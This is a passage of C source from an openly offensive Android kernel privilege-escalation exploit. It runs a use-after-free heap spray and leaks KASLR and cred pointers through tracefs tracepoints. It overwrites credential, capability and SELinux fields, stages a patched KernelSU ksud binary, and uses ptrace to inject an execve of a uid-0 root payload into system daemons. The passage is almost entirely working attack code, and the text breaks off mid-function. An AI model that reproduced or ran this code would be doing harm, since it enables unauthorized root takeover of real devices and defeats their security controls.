		printf("[!] reclaim reserved guards failed\n");
		goto hazard_out;
	}
	printf("[*] hazard: spray\n");
	{
		unsigned int done = 0;

		for (i = 0; i < UAR_RECLAIM_CPUS; i++) {
			unsigned int part = 0;

			if (uar_spray_cpu((unsigned int)reclaim_cpus[i], &srh,
					  UAR_MSGS_PER_CPU, &part)) {
				printf("[!] spray cpu=%d failed part=%u errno=%d\n",
				       reclaim_cpus[i], part, errno);
			}
			printf("[*] hazard: spray cpu=%d n=%u\n",
			       reclaim_cpus[i], part);
			done += part;
		}
		sent = done;
	}
	if (sent == 0) {
		printf("[!] spray produced no objects\n");
		goto hazard_out;
	}
	printf("[*] sprayed %u sr6 objects, purging stale ooo\n", sent);
	if (uar_purge_parent(race.victim_fd)) {
		printf("[!] stale purge failed errno=%d\n", errno);
		goto hazard_out;
	}
	printf("[*] hazard: purge ok\n");
	uar_pause_us(UAR_POST_PURGE_WAIT_US);
	ret = 0;
	goto out;

hazard_out:
	if (race.q_fd >= 0) {
		/* Gate passed but the hazard sequence failed before the Q
		 * close. Do not close anything else; retain every descriptor
		 * and stop retrying. */
		uar_quarantine_fd(race.q_fd);
		race.q_fd = -1;
		if (race.victim_fd >= 0) {
			uar_quarantine_fd(race.victim_fd);
			race.victim_fd = -1;
		}
		for (i = 0; i < race.old_count && i < UAR_OLD_MAX; i++) {
			if (race.old_fds[i] >= 0) {
				uar_quarantine_fd(race.old_fds[i]);
				race.old_fds[i] = -1;
			}
		}
		uar_fatal = 1;
		ret = -2;
		printf("[!] hazard aborted before Q close; %u fds quarantined\n",
		       uar_quarantine_count);
		goto out;
	}
	if (race.victim_fd >= 0) {
		unsigned int part = 0;

		(void)uar_spray_cpu((unsigned int)reclaim_cpus[0],
				    &srh, UAR_SPRAY_Q_COUNT, &part);
		if (uar_purge_parent(race.victim_fd)) {
			printf("[!] hazard purge failed errno=%d; quarantining\n",
			       errno);
			uar_quarantine_fd(race.victim_fd);
			race.victim_fd = -1;
			for (i = 0; i < race.old_count && i < UAR_OLD_MAX; i++) {
				if (race.old_fds[i] >= 0) {
					uar_quarantine_fd(race.old_fds[i]);
					race.old_fds[i] = -1;
				}
			}
			uar_fatal = 1;
			ret = -2;
			goto out;
		}
		uar_pause_us(UAR_POST_PURGE_WAIT_US);
	}
out:
	if (keepers_on)
		uar_stop_keepers(keepers, keeper_ids, keeper_count);
	if (!uar_fatal) {
		uar_spray_reset();
		uar_filler_reset();
		if (guards) {
			uar_close_guards(guards, guard_count);
			free(guards);
		}
		if (race.q_fd >= 0)
			close(race.q_fd);
		if (race.victim_fd >= 0)
			close(race.victim_fd);
		for (i = 0; i < race.old_count && i < UAR_OLD_MAX; i++) {
			if (race.old_fds[i] >= 0)
				close(race.old_fds[i]);
		}
	} else {
		/* Keep guard, filler and spray objects alive so the pwned
		 * allocator state is left untouched until the next reboot. */
		printf("[!] %u quarantine descriptors retained; parked\n",
		       uar_quarantine_count);
	}
	return ret;
}

/* ---- tracefs helpers (reference: xiaowan12/cve-2026-99491-kernel-elevate) ---- */

static int uar_trace_wr(const char *path, const char *s)
{
	int fd = open(path, O_WRONLY);

	if (fd < 0)
		return -1;
	{
		ssize_t n = write(fd, s, strlen(s));
		close(fd);
		return n < 0 ? -1 : 0;
	}
}

static void uar_trace_drain_cpu(int cpu)
{
	static unsigned char tmp[65536];
	char path[160];
	int fd;
	size_t total = 0;

	snprintf(path, sizeof(path), UAR_TRACE_PATH
		 "/per_cpu/cpu%d/trace_pipe_raw", cpu);
	fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
	if (fd < 0)
		return;
	while (total < (16UL << 20)) {
		ssize_t n = read(fd, tmp, sizeof(tmp));

		if (n <= 0)
			break;
		total += (size_t)n;
	}
	close(fd);
}

static void uar_trace_reset(void)
{
	int fd = open(UAR_TRACE_PATH "/trace", O_WRONLY | O_TRUNC);
	int c;

	if (fd >= 0)
		close(fd);
	for (c = 0; c < 8; c++)
		uar_trace_drain_cpu(c);
}

static void uar_trace_kick(void)
{
	size_t n = 4UL << 20;
	unsigned char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
				MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	size_t i;

	if (p == MAP_FAILED)
		return;
	for (i = 0; i < n; i += UAR_TRACE_PAGE_SIZE)
		p[i] = 1;
	munmap(p, n);
}

static int uar_trace_prepare(void)
{
	uar_trace_wr(UAR_TRACE_PATH "/tracing_on", "0");
	uar_trace_reset();
	uar_trace_wr(UAR_TRACE_PATH "/events/kmem/rss_stat/trigger",
		     "!enable_event:kmem:kmem_cache_alloc\n");
	uar_trace_wr(UAR_TRACE_PATH "/events/kmem/rss_stat/trigger",
		     "!enable_event:kmem:kmalloc\n");
	if (uar_trace_wr(UAR_TRACE_PATH "/events/kmem/rss_stat/trigger",
			 "enable_event:kmem:kmem_cache_alloc\n") != 0)
		return -1;
	uar_trace_wr(UAR_TRACE_PATH "/events/kmem/rss_stat/trigger",
		     "enable_event:kmem:kmalloc\n");
	uar_trace_wr(UAR_TRACE_PATH "/tracing_on", "0");
	uar_trace_reset();
	uar_trace_kick();
	usleep(30000);
	uar_trace_wr(UAR_TRACE_PATH "/tracing_on", "0");
	uar_trace_reset();
	return 0;
}

static unsigned int uar_trace_u32(const unsigned char *b, size_t o)
{
	unsigned int v;

	memcpy(&v, b + o, 4);
	return v;
}

static uint64_t uar_trace_u64(const unsigned char *b, size_t o)
{
	uint64_t v;

	memcpy(&v, b + o, 8);
	return v;
}

static long uar_trace_read_cpu(int cpu, unsigned char *buf, size_t cap)
{
	char path[160];
	size_t total = 0;
	int fd;

	snprintf(path, sizeof(path), UAR_TRACE_PATH
		 "/per_cpu/cpu%d/trace_pipe_raw", cpu);
	fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
	if (fd < 0)
		return -1;
	while (total < cap) {
		ssize_t n = read(fd, buf + total, cap - total);

		if (n <= 0)
			break;
		total += (size_t)n;
	}
	close(fd);
	return (long)total;
}

/* Leak the KASLR slide and current cred pointer from the prepare_creds()
 * kmem_cache_alloc tracepoint, triggered by a same-uid setuid()/setgid()
 * commit_creds() call. The trace record stores the full runtime call_site, so
 * slide = call_site - UAR_CRED_SITE_LINK. */
static int uar_trace_leak_self(uint64_t *slide_out, uint64_t *cred_out)
{
	unsigned char *tb = malloc(UAR_TRACE_BUF_BYTES);
	uid_t ruid, euid, suid;
	gid_t rgid, egid, sgid;
	int mode;
	uint64_t site_found = 0, ptr_found = 0;
	int matches = 0;

	if (!tb)
		return -1;
	if (getresuid(&ruid, &euid, &suid) != 0 ||
	    getresgid(&rgid, &egid, &sgid) != 0) {
		free(tb);
		return -1;
	}
	for (mode = 0; mode < 4 && matches == 0; mode++) {
		int rc;
		long tn;
		int cpu;
		int pid_records = 0;

		uar_trace_reset();
		uar_trace_wr(UAR_TRACE_PATH "/tracing_on", "1");
		errno = 0;
		if (mode == 0) {
			rc = (int)syscall(SYS_setuid, ruid);
		} else if (mode == 1) {
			rc = (int)syscall(SYS_setgid, rgid);
		} else if (mode == 2) {
			rc = (int)syscall(SYS_setreuid, ruid, euid);
		} else {
			rc = (int)syscall(SYS_setregid, rgid, egid);
		}
		printf("[*] trace mode=%d rc=%d errno=%d\n", mode, rc, errno);
		uar_trace_wr(UAR_TRACE_PATH "/tracing_on", "0");
		cpu = sched_getcpu();
		if (cpu < 0)
			cpu = 0;
		tn = uar_trace_read_cpu(cpu, tb, UAR_TRACE_BUF_BYTES);
		printf("[*] trace mode=%d cpu=%d tn=%ld\n", mode, cpu, tn);
		if (tn <= 0)
			continue;
		{
			size_t base;

			for (base = 0;
			     base + UAR_TRACE_PAGE_SIZE <= (size_t)tn;
			     base += UAR_TRACE_PAGE_SIZE) {
				uint64_t commit = uar_trace_u64(tb, base + 8);
				size_t o = base + 16;
				size_t end = base + 16 + (size_t)commit;

				if (end > base + UAR_TRACE_PAGE_SIZE)
					end = base + UAR_TRACE_PAGE_SIZE;
				while (o + 4 <= end) {
					unsigned int hdr =
						uar_trace_u32(tb, o);
					unsigned int tl = hdr & 31U;
					unsigned int td = hdr >> 5;
					size_t total;
					int data = 0;
					size_t p;

					if (tl == 29) {
						if (!td)
							break;
						total = 4 +
							uar_trace_u32(tb,
								      o + 4);
					} else if (tl == 30 || tl == 31) {
						total = 8;
					} else if (tl == 0) {
						total = 4 +
							uar_trace_u32(tb,
								      o + 4);
						data = 1;
					} else {
						total = 4 +
							(size_t)tl * 4;
						data = 1;
					}
					p = o + (tl == 0 ? 8 : 4);
					if (data && total >= 28 &&
					    p + 41 <= end &&
					    (int)uar_trace_u32(tb, p + 4) ==
						    (int)getpid()) {
						uint64_t site =
							uar_trace_u64(tb,
								      p + 8);
						uint64_t ptr =
							uar_trace_u64(tb,
								      p + 16);

						pid_records++;
						if (pid_records <= 6)
							printf("[*] trace rec site=%#llx ptr=%#llx\n",
							       (unsigned long long)site,
							       (unsigned long long)ptr);
						if ((site &
						     UAR_SITE_LOW_MASK) ==
						    uar_cred_site_low21) {
							site_found = site;
							ptr_found = ptr;
							matches++;
						}
					}
					if (total < 4)
						break;
					o += total;
				}
			}
		}
		printf("[*] trace mode=%d pid_records=%d matches=%d\n",
		       mode, pid_records, matches);
	}
	free(tb);
	printf("[*] trace cred matches=%d site=%#llx ptr=%#llx\n",
	       matches, (unsigned long long)site_found,
	       (unsigned long long)ptr_found);
	if (!matches)
		return -1;
	{
		uint64_t slide = site_found - uar_cred_site_link;

		if (slide >= UAR_KASLR_MAX_SLIDE ||
		    (slide & (UAR_KASLR_ALIGN - 1)))
			return -1;
		if ((ptr_found >> 48) != UAR_KERNEL_TAG)
			return -1;
		*slide_out = slide;
		*cred_out = ptr_found;
		return 0;
	}
}

/* ---- SELinux / kptr helpers ---- */

static int uar_enforce_read(void)
{
	char b[8];
	int fd = open(UAR_SELINUX_ENFORCE_PATH, O_RDONLY | O_CLOEXEC);
	ssize_t n;

	if (fd < 0)
		return -1;
	n = read(fd, b, sizeof(b) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	return b[0] == '1' ? 1 : 0;
}

/* Read kptr_restrict level. */
static int uar_kptr_read(void)
{
	char b[32];
	int fd = open("/proc/sys/kernel/kptr_restrict", O_RDONLY | O_CLOEXEC);
	ssize_t n;

	if (fd < 0)
		return -1;
	n = read(fd, b, sizeof(b) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	b[n] = 0;
	return atoi(b);
}

/* ---- ksud staging / late-load (reference lifecycle) ---- */

static int uar_ksud_ready;

static int uar_write_file(const char *path, const void *data, size_t len,
			  int mode)
{
	int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
	ssize_t n;
	size_t off = 0;

	if (fd < 0)
		return -1;
	while (off < len) {
		n = write(fd, (const unsigned char *)data + off, len - off);
		if (n <= 0) {
			close(fd);
			return -1;
		}
		off += (size_t)n;
	}
	(void)fchmod(fd, mode);
	close(fd);
	return 0;
}

static int uar_prepare_runtime_files(void)
{
	const char zero_nl[] = "0\n";

	(void)uar_write_file(UAR_KPTR_CONF_PATH, zero_nl, sizeof(zero_nl) - 1,
			     0666);
	(void)uar_write_file(UAR_KSU_LOG_PATH, "", 0, 0666);
	return 0;
}

static unsigned char *uar_read_whole(const char *path, size_t *len_out)
{
	struct stat st;
	unsigned char *buf;
	ssize_t n, got = 0;
	int fd = open(path, O_RDONLY | O_CLOEXEC);

	if (fd < 0)
		return NULL;
	if (fstat(fd, &st) != 0 || st.st_size <= 0 ||
	    st.st_size > (64LL << 20)) {
		close(fd);
		return NULL;
	}
	*len_out = (size_t)st.st_size;
	buf = malloc(*len_out);
	if (!buf) {
		close(fd);
		return NULL;
	}
	while (got < (ssize_t)*len_out) {
		n = read(fd, buf + got, *len_out - (size_t)got);
		if (n <= 0)
			break;
		got += n;
	}
	close(fd);
	if ((size_t)got != *len_out) {
		free(buf);
		return NULL;
	}
	return buf;
}

static int uar_patch_ksud_kptr_buf(unsigned char *buf, size_t len)
{
	static const char path[] = "/proc/sys/kernel/kptr_restrict";
	static const char repl[] = "/data/local/tmp/kptr_restrict2";
	size_t plen = sizeof(path) - 1;
	size_t i;
	int hits = 0;

	_Static_assert(sizeof(path) == sizeof(repl),
		       "kptr path replacement must keep length");
	for (i = 0; i + plen <= len; i++) {
		if (buf[i] != (unsigned char)path[0])
			continue;
		if (memcmp(buf + i, path, plen) == 0) {
			memcpy(buf + i, repl, plen);
			hits++;
			i += plen - 1;
		}
	}
	return hits;
}

static int uar_pm_apk_path(const char *pkg, char *out, size_t cap)
{
	char cmd[320];
	char line[1024];
	FILE *p;
	int ok = -1;

	snprintf(cmd, sizeof(cmd), "/system/bin/pm path %s 2>/dev/null", pkg);
	p = popen(cmd, "r");
	if (!p)
		return -1;
	while (fgets(line, sizeof(line), p)) {
		char *q = strstr(line, "package:");

		if (q) {
			size_t n;

			q += 8;
			n = strcspn(q, "\r\n");
			if (n > 0 && n < cap) {
				memcpy(out, q, n);
				out[n] = 0;
				ok = 0;
			}
			break;
		}
	}
	pclose(p);
	return ok;
}

static int uar_valid_pkg(const char *p)
{
	size_t n = 0;

	if (!p)
		return 0;
	for (; p[n]; n++) {
		char c = p[n];

		if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
		      (c >= '0' && c <= '9') || c == '.' || c == '_'))
			return 0;
	}
	return n > 0 && n < 128;
}

static int uar_stage_ksud_file(const char *lib, const char *pkg)
{
	unsigned char *buf;
	size_t len;
	int hits;

	buf = uar_read_whole(lib, &len);
	if (!buf)
		return -1;
	hits = uar_patch_ksud_kptr_buf(buf, len);
	if (uar_write_file(UAR_KSKUD_STAGE_PATH, buf, len, 0755) == 0) {
		printf("[+] ksud staged from %s (kptr_patch hits=%d)\n",
		       pkg, hits);
		free(buf);
		uar_ksud_ready = 1;
		return 0;
	}
	free(buf);
	return -1;
}

static int uar_is_ksud_lib(const char *path)
{
	static const char marker[] = "userspace/ksud/src/";
	struct stat st;
	unsigned char *buf;
	size_t len;
	int ok = 0;

	if (stat(path, &st) != 0 || st.st_size < (512 << 10) ||
	    st.st_size > (24 << 20))
		return 0;
	buf = uar_read_whole(path, &len);
	if (!buf)
		return 0;
	if (memmem(buf, len, marker, sizeof(marker) - 1) != NULL)
		ok = 1;
	free(buf);
	return ok;
}

static int uar_find_obfuscated_ksud(const char *dir, char *out, size_t cap)
{
	static const char *const subs[] = { "lib/arm64", "lib/arm64-v8a" };
	size_t s;

	for (s = 0; s < sizeof(subs) / sizeof(subs[0]); s++) {
		char base[1200];
		DIR *d;
		struct dirent *e;

		snprintf(base, sizeof(base), "%s/%s", dir, subs[s]);
		d = opendir(base);
		if (!d)
			continue;
		while ((e = readdir(d))) {
			size_t n = strlen(e->d_name);
			char path[1400];

			if (n < 4 || strcmp(e->d_name + n - 3, ".so") != 0)
				continue;
			snprintf(path, sizeof(path), "%s/%s", base, e->d_name);
			if (uar_is_ksud_lib(path)) {
				snprintf(out, cap, "%s", path);
				closedir(d);
				return 0;
			}
		}
		closedir(d);
	}
	return -1;
}

static int uar_stage_ksud_from_apk(void)
{
	const char *env_pkg = getenv("UAR_MANAGER");
	static const char *const defaults[] = {
		"com.resukisu.resukisu",
		"com.sukisu.nova", "com.sukisu.ultra",
		"me.weishu.kernelsu", "com.rifsxd.ksunext",
		"io.github.vvb2060.kernel", "com.baka.ksu",
		"com.fina.ksu", "com.seven.kisu", NULL
	};
	char lib[1200], apk[1024];
	int pass;

	for (pass = 0; pass < 2; pass++) {
		const char *pkg = pass == 0 && uar_valid_pkg(env_pkg) ?
			env_pkg : NULL;
		int idx = 0;

		for (;;) {
			char dir[1024];
			char *slash;
			const char *cur;
			const char *cand[3] = {
				"%s/lib/arm64/libksud.so",
				"%s/lib/arm64-v8a/libksud.so",
				NULL
			};
			int ci;

			if (pass == 0) {
				if (!pkg)
					break;
				cur = pkg;
				pkg = NULL;
			} else {
				cur = defaults[idx++];
				if (!cur)
					break;
			}
			if (uar_pm_apk_path(cur, apk, sizeof(apk)) != 0)
				continue;
			slash = strrchr(apk, '/');
			if (!slash)
				continue;
			*slash = 0;
			snprintf(dir, sizeof(dir), "%s", apk);
			for (ci = 0; cand[ci]; ci++) {
				snprintf(lib, sizeof(lib), cand[ci], dir);
				if (access(lib, R_OK) != 0)
					continue;
				if (uar_stage_ksud_file(lib, cur) == 0)
					return 0;
			}
			/* SukiSU Nova etc. use an obfuscated .so name; identify by
			 * the Rust source-path marker baked into ksud. */
			if (uar_find_obfuscated_ksud(dir, lib, sizeof(lib)) == 0 &&
			    uar_stage_ksud_file(lib, cur) == 0)
				return 0;
		}
	}
	return -1;
}

static int uar_kernel_module_live(const char *name)
{
	FILE *f = fopen("/proc/modules", "r");
	char line[512];
	size_t n = strlen(name);
	int found = 0;

	if (!f)
		return 0;
	while (fgets(line, sizeof(line), f)) {
		if (strncmp(line, name, n) == 0 &&
		    (line[n] == ' ' || line[n] == '\t')) {
			found = 1;
			break;
		}
	}
	fclose(f);
	return found;
}

static int uar_kernel_module_ready(const char *name)
{
	FILE *f = fopen("/proc/modules", "r");
	char line[512];
	size_t n = strlen(name);
	int ready = 0;

	if (!f)
		return 0;
	while (fgets(line, sizeof(line), f)) {
		if (strncmp(line, name, n) == 0 &&
		    (line[n] == ' ' || line[n] == '\t') &&
		    strstr(line, " Live ") != NULL) {
			ready = 1;
			break;
		}
	}
	fclose(f);
	return ready;
}

static int uar_check_target_kernel(void)
{
	struct utsname uts;

	if (uname(&uts) != 0) {
		printf("[!] uname failed errno=%d\n", errno);
		return -1;
	}
	if (strstr(uts.release, UAR_KERNEL_MATCH) == NULL) {
		printf("[!] unsupported kernel: %s (expected %s)\n",
		       uts.release, UAR_KERNEL_MATCH);
		return -1;
	}
	printf("[+] target kernel: %s\n", uts.release);
	return 0;
}

static void uar_write_result(int ok)
{
	char boot_id[128] = "";
	char line[256];
	char path[128];
	FILE *f;
	int n;

	f = fopen("/proc/sys/kernel/random/boot_id", "r");
	if (f) {
		if (fgets(boot_id, sizeof(boot_id), f) != NULL) {
			size_t len = strlen(boot_id);

			while (len > 0 && (boot_id[len - 1] == '\n' ||
			       boot_id[len - 1] == '\r' ||
			       boot_id[len - 1] == ' ')) {
				boot_id[len - 1] = '\0';
				len--;
			}
		}
		fclose(f);
	}
	n = snprintf(line, sizeof(line), "%s %s\n",
		     ok ? "success" : "failed", boot_id);
	if (n <= 0)
		return;
	(void)mkdir(UAR_RESULT_DIR, 0777);
	snprintf(path, sizeof(path), "%s", UAR_RESULT_PATH);
	(void)unlink(path);
	(void)uar_write_file(path, line, (size_t)n, 0666);
}

static void uar_terminal_marker(void)
{
	printf("[i] terminal signals ignored; safe to close this terminal now\n");
	fflush(stdout);
}

enum uar_write_kind {
	UAR_WR_KPTR = 0,
	UAR_WR_UID,
	UAR_WR_GID,
	UAR_WR_EUID,
	UAR_WR_EGID,
	UAR_WR_FSUID,
	UAR_WR_FSGID,
	UAR_WR_CAP_INH_LO,
	UAR_WR_CAP_INH_HI,
	UAR_WR_CAP_PRM_LO,
	UAR_WR_CAP_PRM_HI,
	UAR_WR_CAP_EFF_LO,
	UAR_WR_CAP_EFF_HI,
	UAR_WR_CAP_BSET_LO,
	UAR_WR_CAP_BSET_HI,
	UAR_WR_CAP_AMB_LO,
	UAR_WR_CAP_AMB_HI,
	UAR_WR_SELINUX
};

static int uar_get_caps(uint64_t *inheritable, uint64_t *permitted,
			uint64_t *effective)
{
	struct __user_cap_header_struct header;
	struct __user_cap_data_struct data[2];

	memset(&header, 0, sizeof(header));
	memset(data, 0, sizeof(data));
	header.version = _LINUX_CAPABILITY_VERSION_3;
	header.pid = 0;
	if (syscall(SYS_capget, &header, data))
		return -1;
	*inheritable = (uint64_t)data[0].inheritable |
		       ((uint64_t)data[1].inheritable << 32);
	*permitted = (uint64_t)data[0].permitted |
		     ((uint64_t)data[1].permitted << 32);
	*effective = (uint64_t)data[0].effective |
		     ((uint64_t)data[1].effective << 32);
	return 0;
}

static uint64_t uar_get_bset_mask(void)
{
	uint64_t mask = 0;
	int cap;

	for (cap = 0; cap <= 40; cap++) {
		if (prctl(PR_CAPBSET_READ, cap, 0, 0, 0) == 1)
			mask |= 1ULL << cap;
	}
	return mask;
}

static uint64_t uar_get_ambient_mask(void)
{
	uint64_t mask = 0;
	int cap;

	for (cap = 0; cap <= 40; cap++) {
		if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_IS_SET, cap, 0, 0) == 1)
			mask |= 1ULL << cap;
	}
	return mask;
}

static uint32_t uar_get_field(int kind)
{
	uid_t ruid = 0, euid = 0, suid = 0;
	gid_t rgid = 0, egid = 0, sgid = 0;
	uint64_t inh = 0, prm = 0, eff = 0;
	uint64_t v = 0;
	int set_idx;
	int high;

	switch (kind) {
	case UAR_WR_KPTR: {
		int k = uar_kptr_read();

		return k < 0 ? 0U : (uint32_t)k;
	}
	case UAR_WR_UID:
		return (uint32_t)getuid();
	case UAR_WR_GID:
		return (uint32_t)getgid();
	case UAR_WR_EUID:
		(void)getresuid(&ruid, &euid, &suid);
		return (uint32_t)euid;
	case UAR_WR_EGID:
		(void)getresgid(&rgid, &egid, &sgid);
		return (uint32_t)egid;
	case UAR_WR_FSUID:
		return (uint32_t)(uid_t)syscall(SYS_setfsuid, (uid_t)-1);
	case UAR_WR_FSGID:
		return (uint32_t)(gid_t)syscall(SYS_setfsgid, (gid_t)-1);
	case UAR_WR_SELINUX:
		return uar_enforce_read() == 1 ? 1U : 0U;
	default:
		break;
	}
	if (kind >= UAR_WR_CAP_INH_LO && kind <= UAR_WR_CAP_AMB_HI) {
		int off = kind - UAR_WR_CAP_INH_LO;

		set_idx = off / 2;
		high = off & 1;
		if (uar_get_caps(&inh, &prm, &eff))
			return 0;
		switch (set_idx) {
		case 0:
			v = inh;
			break;
		case 1:
			v = prm;
			break;
		case 2:
			v = eff;
			break;
		case 3:
			v = uar_get_bset_mask();
			break;
		case 4:
			v = uar_get_ambient_mask();
			break;
		default:
			v = 0;
			break;
		}
		return high ? (uint32_t)(v >> 32) : (uint32_t)v;
	}
	return 0;
}

static int uar_do_write(struct sock_filter *program, int kind,
			uint64_t target, uint32_t desired)
{
	unsigned int attempt;

	for (attempt = 0; attempt < 48U; attempt++) {
		uint32_t current = uar_get_field(kind);
		uint32_t delta;
		unsigned int tries;

		if (current == desired)
			return 0;
		delta = current - desired;
		if (delta == 0)
			return 0;
		for (tries = 0; tries < 4U; tries++) {
			int sr = uar_exploit_stage(program, target, delta);

			if (sr == -2 || uar_fatal)
				return -1;
			if (sr == 0) {
				if (uar_get_field(kind) != current)
					break;
			}
		}
		if (uar_fatal)
			return -1;
	}
	return uar_get_field(kind) == desired ? 0 : -1;
}

/* ---- ptrace inject a uid-0 ROOT payload (adapted from RebirthRoot) ---- */

#define UAR_ROOT_MARKER_PATH "/data/local/tmp/UAR_ROOTED"
#define UAR_ROOT_PAYLOAD_PATH "/data/local/tmp/uar_root_payload"

struct uar_inject_regs {
	unsigned long regs[31];
	unsigned long sp;
	unsigned long pc;
	unsigned long pstate;
};

static int uar_read_remote(pid_t pid, unsigned long address, void *buffer,
			   size_t length)
{
	struct iovec local = { .iov_base = buffer, .iov_len = length };
	struct iovec remote = { .iov_base = (void *)address, .iov_len = length };
	ssize_t got = process_vm_readv(pid, &local, 1, &remote, 1, 0);

	return got == (ssize_t)length ? 0 : -1;
}

static int uar_write_remote(pid_t pid, unsigned long address,
			    const void *buffer, size_t length)
{
	const unsigned char *bytes = buffer;
	size_t done = 0;

	while (done < length) {
		unsigned long at = address + done;
		size_t left = length - done;

		if (left >= 8 && (at & 7U) == 0) {
			unsigned long value = 0;

			memcpy(&value, bytes + done, 8);
			if (ptrace(PTRACE_POKEDATA, pid, (void *)at,
				   (void *)value) < 0)
				return -1;
			done += 8;
			continue;
		}
		if ((at & 7U) == 0) {
			unsigned long value = 0;
			size_t count = left < 8 ? left : 8;

			memcpy(&value, bytes + done, count);
			if (ptrace(PTRACE_POKEDATA, pid, (void *)at,
				   (void *)value) < 0)
				return -1;
			done += count;
			continue;
		}
		{
			unsigned long base = at & ~7UL;
			size_t offset = at - base;
			size_t count = 8 - offset;
			unsigned long value;

			if (count > left)
				count = left;
			errno = 0;
			value = (unsigned long)ptrace(PTRACE_PEEKDATA, pid,
						      (void *)base, 0);
			if (errno != 0)
				return -1;
			memcpy((unsigned char *)&value + offset,
			       bytes + done, count);
			if (ptrace(PTRACE_POKEDATA, pid, (void *)base,
				   (void *)value) < 0)
				return -1;
			done += count;
		}
	}
	return 0;
}

static unsigned long uar_find_svc_gadget(pid_t pid)
{
	char path[64], line[512];
	FILE *maps;
	unsigned long found = 0;
	unsigned char *buffer = malloc(1U << 20);

	if (buffer == NULL)
		return 0;
	snprintf(path, sizeof(path), "/proc/%d/maps", (int)pid);
	maps = fopen(path, "r");
	if (maps == NULL) {
		free(buffer);
		return 0;
	}
	while (fgets(line, sizeof(line), maps) != NULL) {
		unsigned long start, end;
		char perms[8];
		unsigned long address;
		size_t chunk;

		if (sscanf(line, "%lx-%lx %7s", &start, &end, perms) < 3 ||
		    strchr(perms, 'x') == NULL)
			continue;
		if (end - start > (1UL << 24))
			end = start + (1UL << 24);
		for (address = start; address < end; address += chunk) {
			size_t i;

			chunk = end - address;
			if (chunk > (1U << 20))
				chunk = 1U << 20;
			if (uar_read_remote(pid, address, buffer, chunk) != 0)
				break;
			for (i = 0; i + 4 <= chunk; i += 4) {
				uint32_t word;

				memcpy(&word, buffer + i, 4);
				if (word == 0xd4000001U) {
					found = address + i;
					break;
				}
			}
			if (found != 0)
				break;
		}
		if (found != 0)
			break;
	}
	fclose(maps);
	free(buffer);
	return found;
}

static int uar_inject_execve(pid_t pid, const char *path, char *const argv[])
{
	int status = 0;
	struct uar_inject_regs regs;
	struct iovec iov = { .iov_base = &regs, .iov_len = sizeof(regs) };
	unsigned long gadget, remote, path_address, argv_address;
	unsigned char *blob;
	size_t total = 0, off = 0, argc = 0, i;
	unsigned long arg_addresses[16];

	memset(&regs, 0, sizeof(regs));
	if (ptrace(PTRACE_ATTACH, pid, 0, 0) != 0)
		return -1;
	if (waitpid(pid, &status, 0) < 0 ||
	    ptrace(PTRACE_GETREGSET, pid, (void *)NT_PRSTATUS, &iov) != 0) {
		(void)ptrace(PTRACE_DETACH, pid, 0, 0);
		return -1;
	}
	gadget = uar_find_svc_gadget(pid);
	if (gadget == 0) {
		(void)ptrace(PTRACE_DETACH, pid, 0, 0);
		return -1;
	}
	total = (strlen(path) + 1 + 7U) & ~7UL;
	while (argv[argc] != NULL && argc < 15)
		argc++;
	for (i = 0; i < argc; i++)
		total += (strlen(argv[i]) + 1 + 7U) & ~7UL;
	total = (total + 7U) & ~7UL;
	{
		size_t argv_offset = total;

		total += (argc + 1U) * 8U;
		if (total > 0x1800U)
			goto fail;
		blob = calloc(1, total);
		if (blob == NULL)
			goto fail;
		remote = (regs.sp - 0x2000U) & ~7UL;
		path_address = remote;
		memcpy(blob, path, strlen(path) + 1);
		off = (strlen(path) + 1 + 7U) & ~7UL;
		for (i = 0; i < argc; i++) {
			arg_addresses[i] = remote + off;
			memcpy(blob + off, argv[i], strlen(argv[i]) + 1);
			off += (strlen(argv[i]) + 1 + 7U) & ~7UL;
		}
		for (i = 0; i < argc; i++)
			memcpy(blob + argv_offset + i * 8U,
			       &arg_addresses[i], 8);
		argv_address = remote + argv_offset;
		if (uar_write_remote(pid, remote, blob, total) != 0) {
			free(blob);
			goto fail;
		}
		free(blob);
	}
	regs.regs[0] = path_address;
	regs.regs[1] = argv_address;
	regs.regs[2] = 0;
	regs.regs[8] = 221;
	regs.pc = gadget;
	if (ptrace(PTRACE_SETREGSET, pid, (void *)NT_PRSTATUS, &iov) != 0)
		goto fail;
	(void)ptrace(PTRACE_DETACH, pid, 0, 0);
	return 0;
fail:
	(void)ptrace(PTRACE_DETACH, pid, 0, 0);
	return -1;
}

static int uar_read_status_field(pid_t pid, int *uid, int *seccomp,
				 char *name_out, size_t name_size)
{
	char path[64], line[512];
	FILE *f;
	int got_uid = -1, got_seccomp = -1;

	snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
	f = fopen(path, "r");
	if (f == NULL)
		return -1;
	while (fgets(line, sizeof(line), f) != NULL) {
		if (strncmp(line, "Name:", 5) == 0 && name_out != NULL) {
			(void)sscanf(line + 5, "%*[ \t]%63s", name_out);
		} else if (strncmp(line, "Uid:", 4) == 0) {
			(void)sscanf(line + 4, "%d", &got_uid);
		} else if (strncmp(line, "Seccomp:", 8) == 0) {
			(void)sscanf(line + 8, "%d", &got_seccomp);
		}
	}
	fclose(f);
	*uid = got_uid;
	*seccomp = got_seccomp;
	if (name_out != NULL && name_size > 0)
		name_out[name_size - 1] = '\0';
	return 0;
}

static bool uar_root_via_ptrace(void)
{
	static const char *preferred[] = {
		"update_engine", "msm_irqbalance", "nt_key_monitor",
		"qcom-system-daemon"
	};
	char *argv[6] = { (char *)UAR_ROOT_PAYLOAD_PATH,
			  (char *)"--serve", NULL, NULL, NULL, NULL };
	unsigned int argc = 2;
	pid_t me = getpid();
	unsigned int pass;

	if (uar_kmi[0]) {
		argv[argc++] = (char *)"--kmi";
		argv[argc++] = uar_kmi;
	}

	(void)unlink(UAR_ROOT_MARKER_PATH);
	for (pass = 0; pass < 2; pass++) {
		struct {
			pid_t pid;
			int rank;
			char name[64];
			char cmdline[256];
		} list[32];
		bool used[32] = { false };
		unsigned int count = 0, done = 0;
		DIR *directory = opendir("/proc");
		struct dirent *entry;

		if (directory == NULL)
			return false;
		while ((entry = readdir(directory)) != NULL) {
			pid_t pid;
			char *end;
